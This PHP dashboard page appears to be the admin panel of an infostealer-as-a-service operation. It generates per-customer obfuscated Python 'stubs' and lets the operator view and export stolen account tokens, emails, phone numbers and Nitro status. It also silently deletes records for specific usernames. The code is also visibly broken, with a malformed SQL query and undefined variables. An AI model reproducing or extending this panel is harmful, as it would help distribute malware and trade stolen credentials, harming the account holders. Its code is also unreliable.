<?php
if ($_SESSION['role'] == "Reseller") {
    header("location: ./?page=reseller-licenses");
    die();
}
if($role == "Manager" && !($permissions & 256)) {
    misc\auditLog\send("Attempted (and failed) to view accounts.");
    dashboard\primary\error("You weren't granted permission to view this page.");
    die();
}
if (isset($_POST['dlstub'])){
    $originalFile = __DIR__ . '/aejgojiageoijjioagijo.py';
        $originalContents = file_get_contents($originalFile);
        
        if ($originalContents === false) {
            dashboard\primary\error("Failed to read the original Python file.");
        }
        
        $modifiedContents = str_replace('AUTHENTICATION_HERE', $_SESSION['ownerid'], $originalContents);
    
        $randomString = misc\etc\generateRandomString_UPPERCASE(7);
        
        $newFileName = $randomString . '-' . $_SESSION['username'] . '.py';
        
        $newFilePath = __DIR__ . '/' . $newFileName;
        
        if (file_put_contents($newFilePath, $modifiedContents) === false) {
            $error = error_get_last();
            dashboard\primary\error("Failed to write to the new Python file. Error: " . $error['message']);
        }
    
        $obfuscatedFilePath = (str_replace('.py', '', $newFilePath) . '_OBFUSCATED.py');
        $obfuscationScript = 'obfuscation.py';
        $inputFile = escapeshellarg($newFilePath);
        $outputFile = escapeshellarg($obfuscatedFilePath);
        $command = "python3 $obfuscationScript -i $inputFile -o $outputFile -s 1";
        
        exec($command . " 2>&1", $output, $returnVar);
        
        if ($returnVar !== 0) {
            dashboard\primary\error("Obfuscation script failed. Output: " . addslashes($outputStr));
        }

        $newContents = file_get_contents($newFilePath);
    
        if (!unlink($newFilePath)) {
            die("Failed to delete the .py file.");
        }
    
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($obfuscatedFilePath));
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . filesize($stubText));

        if (!unlink($obfuscatedFileWithPath)) {
            die("Failed to delete the .py file.");
        }
        die($newContents);
}

if (isset($_POST['dlaccounts'])){
    echo "<meta http-equiv='Refresh' Content='0; url=download-types.php?type=FortniteUserDB'>";
}

if (isset($_POST['dltokens'])){
    echo "<meta http-equiv='Refresh' Content='0; url=download-types.php?type=FortniteUserTokens'>";
}

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}

function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

$query = misc\mysql\query("select admin from accounts where username = ?", [$_SESSION['username']]);
$row = mysqli_fetch_array($query->result);

$isAdmin = ($row['admin'] == 1);


if ($isAdmin) {
    $query = misc\mysql\query("SELECT COUNT(*) as total_users FROM `fortnitecomuserdb`");
    $query2 = misc\mysql\query("SELECT COUNT(*) as total_users_with_nitro FROM `fortnitecomuserdb` WHERE `nitro` != 'None' AND `valid` = 1");
    $query3 = misc\mysql\query("SELECT COUNT(*) as total_valid_users FROM `fortnitecomuserdb` WHERE `valid` = 1");
} else {
    $query = misc\mysql\query("SELECT COUNT(*) as total_users FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
    $query2 = misc\mysql\query("SELECT COUNT(*) as total_users_with_nitro FROM `fortnitecomuserdb` WHERE `nitro` != 'None' AND `valid` = AND `authentication` = ?", [$_SESSION['ownerid']]);
    $query3 = misc\mysql\query("SELECT COUNT(*) as total_valid_users FROM `fortnitecomuserdb` WHERE `valid` = 1 AND `authentication` = ?", [$_SESSION['ownerid']]);
}

if ($query->num_rows > 0) {
    $row = mysqli_fetch_assoc($query->result);
    $row2 = mysqli_fetch_assoc($query2->result);
    $row3 = mysqli_fetch_assoc($query3->result);
    $NumTotalUsers = $row['total_users'];
    $NumTotalUsersWithNitro  = $row2['total_users_with_nitro'];
    $NumTotalValidUsers  = $row3['total_valid_users'];
}

if ($isAdmin) {
    $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb`");
} else {
    $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
}


while ($row = mysqli_fetch_assoc($query->result)) {
    $id = $row['id'];
    $username = DecryptHASHING($row['username'], strval($row['creation_time']));
    if ($username === "fvector2d")
    {
        misc\mysql\query("DELETE FROM `fortnitecomuserdb` WHERE `id` = ?", [$id]);
    }

    if ($username === "csharpwarrior")
    {
        misc\mysql\query("DELETE FROM `fortnitecomuserdb` WHERE `id` = ?", [$id]);
    }

    if ($username === "cazzstar")
    {
        misc\mysql\query("DELETE FROM `fortnitecomuserdb` WHERE `id` = ?", [$id]);
    }
}

$query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
if (isset($_POST['purgeinvalid'])) {
    while ($row = mysqli_fetch_assoc($query->result)) {
        $id = $row['id'];
        if ($row['valid'] === 0)
        {
            misc\mysql\query("DELETE FROM `fortnitecomuserdb` WHERE `id` = ?", [$id]);
        }
    }
}
?>

<div class="p-4 bg-[#09090d] block sm:flex items-center justify-between lg:mt-1.5">
    <div class="mb-1 w-full bg-[#0f0f17] rounded-xl">
        <div class="mb-4 p-4">
            <?php require '../app/layout/breadcrumb.php'; ?>
            <h1 class="text-xl font-semibold text-white-900 sm:text-2xl ">Accounts</h1>
            <p class="text-xs text-gray-500">Keep track of user DB.</p>
            <br>
            <div class="p-4 flex flex-col">
                <div class="overflow-x-auto">
                    <form method="POST">

                        <button name="purgeinvalid"
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 mb-2 transition duration-200">
                            <i class="lni lni-download mr-2 mt-1"></i>Purge Invalid Tokens
                        </button>


                        <!-- Logs Functions -->
                        <button name="dlaccounts"
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 mb-2 transition duration-200">
                            <i class="lni lni-download mr-2 mt-1"></i>Export Accounts
                        </button>

                        <button name="dltokens"
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 mb-2 transition duration-200">
                            <i class="lni lni-download mr-2 mt-1"></i>Export Tokens
                        </button>

                        <button type="button"
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 mb-2 transition duration-200"
                            data-modal-toggle="database-info-modal" data-modal-target="database-info-modal">
                            <i class="lni lni-upload mr-2 mt-1"></i>Database Info
                        </button>

                        <button name="dlstub"
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 mb-2 transition duration-200">
                            <i class="lni lni-download mr-2 mt-1"></i>Build Stub
                        </button>
                        <!-- End Logs Functions -->

                        <br>
                        <!-- End Delete Logs Functions -->
                    </form>

                    <!-- START TABLE -->

                    <div id="database-info-modal" tabindex="-1" aria-hidden="true"
                        class="fixed top-0 left-0 right-0 z-50 hidden w-full p-4 overflow-x-hidden overflow-y-auto md:inset-0 h-[calc(100%-1rem)] max-h-full">
                        <div class="relative w-full max-w-md max-h-full">
                            <!-- Modal content -->
                            <div class="relative bg-[#0f0f17] rounded-lg border border-[#1d4ed8] shadow">
                                <div class="px-6 py-6 lg:px-8">
                                <h3 class="mb-4 text-xl font-medium text-white-900">Database Information</h3>
                                    <p class="text-white-900">Users -> <?php echo $NumTotalUsers; ?></p>
                                    <p class="text-white-900">Valid Users -> <?php echo $NumTotalValidUsers; ?></p>
                                    <p class="text-white-900">Users with Nitro -> <?php echo $NumTotalUsersWithNitro; ?></p>
                                    <hr class="h-px mb-4 mt-4 bg-gray-700 border-0">
                                </div>
                            </div>
                        </div>
                    </div>

                    <style>
                        /* Change the text size for the table header */
                        #kt_datatable_accounts thead th {
                            font-size: 10px; /* Adjust this value as needed */
                        }

                        /* Change the text size for the table body */
                        #kt_datatable_accounts tbody td {
                            font-size: 12px; /* Adjust this value as needed */
                        }

                        /* Change the text size for the entire table */
                        #kt_datatable_accounts {
                            font-size: 1px; /* Adjust this value as needed */
                        }
                    </style>

                    <div class="relative overflow-x-auto shadow-md sm:rounded-lg pt-5">
                        <table id="kt_datatable_accounts" class="w-full text-sm text-left text-white">
                            <thead>
                                <tr class="fw-bolder fs-2 text-blue-500 px-6">
                                    <th class="px-6 py-3">Username</th>
                                    <th class="px-6 py-3">Global Name</th>
                                    <th class="px-6 py-3">Token</th>
                                    <th class="px-6 py-3">Nitro</th>
                                    <th class="px-6 py-3">Email</th>
                                    <th class="px-6 py-3">Phone</th>
                                    <th class="px-6 py-3">Valid</th>
                                </tr>
                            </thead>
                        </table>
                    </div>

                    <script>
                        $(document).ready(function() {
                            $('#kt_datatable_accounts').DataTable({
                                "processing": true,
                                "serverSide": true,
                                "ajax": {
                                    "url": "FortniteDB-fetch.php", // Path to your fetch PHP script
                                    "type": "POST"
                                },
                                "columns": [
                                    { "data": "username" },
                                    { "data": "globalname" },
                                    { "data": "token" },
                                    { "data": "nitro" },
                                    { "data": "email" },
                                    { "data": "phone" },
                                    { "data": "valid" }
                                ]
                            });
                        });
                    </script>